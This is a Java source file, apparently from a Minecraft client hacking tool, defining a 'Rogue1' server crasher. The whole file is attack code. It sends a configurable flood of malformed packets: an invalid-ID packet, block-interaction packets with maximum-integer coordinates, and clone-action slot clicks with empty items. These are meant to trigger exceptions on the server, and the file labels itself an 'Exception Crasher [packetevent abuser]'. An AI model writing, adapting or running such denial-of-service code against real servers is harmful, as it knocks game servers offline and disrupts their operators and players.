package us.whitedev.crashers.impl;

import it.unimi.dsi.fastutil.ints.Int2ObjectArrayMap;
import net.minecraft.item.ItemStack;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.network.packet.c2s.play.PlayerInteractBlockC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.util.Hand;
import net.minecraft.util.hit.BlockHitResult;
import net.minecraft.util.math.BlockPos;
import net.minecraft.util.math.Direction;
import net.minecraft.util.math.Vec3d;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.ExceptionPacket;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.List;

public class Rogue1 implements Crasher {
    private static final String METHOD_NAME = "Rogue1";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        boolean invalidId = args[3].equals("true");
        boolean handException = args[4].equals("true");
        boolean clickException = args[5].equals("true");
        setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);

        for (int i = 0; i < packets; i++) {
            if (invalidId) PacketHelper.send(new ExceptionPacket());
            if (handException) PacketHelper.send(new PlayerInteractBlockC2SPacket(
                    Hand.MAIN_HAND,
                    new BlockHitResult(Vec3d.ZERO, Direction.DOWN,
                            new BlockPos(Integer.MAX_VALUE, Integer.MAX_VALUE, Integer.MAX_VALUE), true),
                    Integer.MAX_VALUE));
            if (clickException) PacketHelper.send(new ClickSlotC2SPacket(
                    0, 0, 1, 1, SlotActionType.CLONE, ItemStack.EMPTY, new Int2ObjectArrayMap<>()));
        }

        setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "packets[100], invalidId[true], handException[false], clickException[false]"; }
    @Override public String getDescription() { return "Exception Crasher [packetevent abuser]"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Packets", OptionType.INTEGER),
            new OptionUtil("InvalidID", OptionType.BOOLEAN),
            new OptionUtil("HandException", OptionType.BOOLEAN),
            new OptionUtil("ClickException", OptionType.BOOLEAN)
        );
    }
}
